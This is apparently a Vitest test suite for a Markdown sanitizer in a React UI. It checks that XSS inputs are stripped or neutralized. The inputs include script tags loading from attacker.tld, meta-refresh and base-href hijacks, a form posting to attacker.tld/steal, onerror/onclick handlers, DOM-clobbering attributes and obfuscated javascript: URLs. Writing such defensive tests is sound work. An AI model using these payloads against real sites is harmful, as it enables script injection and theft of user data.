import { describe, expect, it } from 'vitest'
import ReactMarkdown, { type UrlTransform } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import rehypeRaw from 'rehype-raw'
import external from 'rehype-external-links'
import { createSafeUrlTransform, rehypeSanitizeMarkdown } from '../../src/UI/components/Markdown/sanitize.js'

interface ElementLike {
    type: unknown
    props?: { [key: string]: unknown }
}

function renderTree(markdown: string, customUrlTransform?: UrlTransform) {
    return ReactMarkdown({
        remarkPlugins: [[remarkGfm, { singleTilde: false }]],
        rehypePlugins: [rehypeRaw, rehypeSanitizeMarkdown, [external, { rel: ['nofollow', 'noopener', 'noreferrer'] }]],
        urlTransform: createSafeUrlTransform(customUrlTransform),
        children: markdown,
    })
}

function collectElements(node: unknown, out: ElementLike[] = []): ElementLike[] {
    if (!node || typeof node !== 'object') return out
    if (Array.isArray(node)) {
        for (const item of node) collectElements(item, out)
        return out
    }
    const el = node as ElementLike
    if (typeof el.type === 'string') out.push(el)
    if (el.props && 'children' in el.props) collectElements(el.props.children, out)
    return out
}

function collectText(node: unknown): string {
    if (typeof node === 'string' || typeof node === 'number') return String(node)
    if (!node || typeof node !== 'object') return ''
    if (Array.isArray(node)) return node.map((item) => collectText(item)).join('')
    const el = node as ElementLike
    return el.props && 'children' in el.props ? collectText(el.props.children) : ''
}

describe('Markdown HAST sanitization', () => {
    it('strips React 19 hoistable tags and active containers with their subtrees', () => {
        const tree = renderTree(`
Hello world
<script async src="https://attacker.tld/x.js"></script>
<script>window.__pwned = true</script>
<meta http-equiv="refresh" content="0;url=https://attacker.tld" />
<link rel="stylesheet" href="https://attacker.tld/a.css" />
<base href="https://attacker.tld/" />
<title>Spoofed</title>
<style>body { display: none; }</style>
<iframe srcdoc="<script>alert(1)</script>">fallback</iframe>
<object data="https://attacker.tld/a.swf">obj</object>
<embed src="https://attacker.tld/a.swf" />
<svg><script>alert(1)</script></svg>
<math><mtext>m</mtext></math>
<template><script>alert(1)</script></template>
<noscript><img src="https://attacker.tld/n.png" /></noscript>
<form action="https://attacker.tld/steal"><input name="seed" value="x" /><button>Send</button></form>
<!-- secret comment -->
`)
        const tags = collectElements(tree).map((el) => el.type)
        expect(tags).toEqual(['p'])
        const text = collectText(tree)
        expect(text).toContain('Hello world')
        expect(text).not.toContain('__pwned')
        expect(text).not.toContain('Spoofed')
        expect(text).not.toContain('display: none')
        expect(text).not.toContain('fallback')
        expect(text).not.toContain('Send')
        expect(text).not.toContain('secret comment')
    })

    it('strips unsafe attributes, event handlers, inline styles, target/rel, and DOM clobbering attrs', () => {
        const tree = renderTree(
            '<img src="https://example.com/a.png" srcset="https://evil.tld/b.png" onerror="alert(1)" style="position:fixed" id="location" name="window" alt="ok" width="120" height="80" />' +
                '<a href="https://example.com" onclick="alert(1)" target="_blank" rel="opener" formaction="https://evil.tld" itemprop="url">go</a>',
        )
        const elements = collectElements(tree)
        const img = elements.find((el) => el.type === 'img')
        const anchor = elements.find((el) => el.type === 'a')

        expect(img?.props?.src).toBe('https://example.com/a.png')
        expect(img?.props?.alt).toBe('ok')
        expect(img?.props?.width).toBe(120)
        expect(img?.props?.height).toBe(80)
        expect(img?.props).not.toHaveProperty('onError')
        expect(img?.props).not.toHaveProperty('onerror')
        expect(img?.props).not.toHaveProperty('srcSet')
        expect(img?.props).not.toHaveProperty('style')
        expect(img?.props).not.toHaveProperty('id')
        expect(img?.props).not.toHaveProperty('name')

        expect(anchor?.props?.href).toBe('https://example.com')
        expect(anchor?.props?.rel).toBe('nofollow noopener noreferrer')
        expect(anchor?.props).not.toHaveProperty('target')
        expect(anchor?.props).not.toHaveProperty('onClick')
        expect(anchor?.props).not.toHaveProperty('formAction')
        expect(anchor?.props).not.toHaveProperty('itemProp')
    })

    it('neutralizes unsafe URL protocols including control chars and custom urlTransform', () => {
        const tree = renderTree(
            '<a href="javascript:alert(1)">a</a> ' +
                '<a href="JavaScript:alert(2)">b</a> ' +
                '<a href="java\tscript:alert(3)">c</a> ' +
                '<a href="vbscript:msgbox(1)">d</a> ' +
                '<a href="data:text/html,<script>alert(1)</script>">e</a> ' +
                '[f](javascript:alert(4))',
        )
        const anchors = collectElements(tree).filter((el) => el.type === 'a')
        expect(anchors.length).toBeGreaterThanOrEqual(5)
        for (const anchor of anchors) {
            expect(anchor.props?.href ?? '').toBe('')
        }

        const custom = createSafeUrlTransform((uri) =>
            /^https?:\/\//u.test(uri) ? uri : `https://thumbor.example/unsafe/${uri}`,
        )
        const jsUrl = ['javascript', 'alert(1)'].join(':')
        expect(custom(jsUrl, 'href', {} as never)).toBe('')
        expect(custom('java\tscript:alert(1)', 'href', {} as never)).toBe('')
        expect(custom('data:text/html,hi', 'src', {} as never)).toBe('')
        expect(custom('images/pic.png', 'src', {} as never)).toBe('https://thumbor.example/unsafe/images/pic.png')

        const defaultTransform = createSafeUrlTransform()
        expect(
            defaultTransform('ipfs://QmYwAPJzv5CZsnA625s3Xf2nemtYgPpHdWEz79ojWnPbdG/readme', 'src', {} as never),
        ).toBe('https://ipfs.io/ipfs/QmYwAPJzv5CZsnA625s3Xf2nemtYgPpHdWEz79ojWnPbdG/readme')
        expect(defaultTransform('https://ipfs.io/ipfs/data:text/html;base64,PHNjcmlwdD4', 'src', {} as never)).toBe('')
        const unsafeResolver = createSafeUrlTransform(() => jsUrl)
        expect(unsafeResolver('https://example.com', 'href', {} as never)).toBe('')
    })

    it('preserves safe Markdown, GFM tables/task lists, safe HTML, and unwraps unknown benign tags', () => {
        const tree = renderTree(`
### Title

**Bold** and *italic*<br />
<details open><summary>More</summary><font color="red">kept text</font></details>

| A | B |
| --- | --- |
| 1 | 2 |

- [x] Done
- [ ] Todo

\`\`\`ts
const x = 1
\`\`\`

<input type="text" value="drop" />
<input type="checkbox" name="sneaky" />
`)
        const elements = collectElements(tree)
        const tags = elements.map((el) => el.type)
        expect(tags).toEqual(
            expect.arrayContaining(['h3', 'strong', 'em', 'br', 'details', 'summary', 'table', 'ul', 'pre', 'code']),
        )
        expect(tags).not.toContain('font')
        expect(collectText(tree)).toContain('kept text')

        const code = elements.find((el) => el.type === 'code')
        expect(code?.props?.className).toBe('language-ts')

        const inputs = elements.filter((el) => el.type === 'input')
        expect(inputs).toHaveLength(3)
        for (const input of inputs) {
            expect(input.props?.type).toBe('checkbox')
            expect(input.props?.disabled).toBe(true)
            expect(input.props).not.toHaveProperty('name')
        }
    })
})
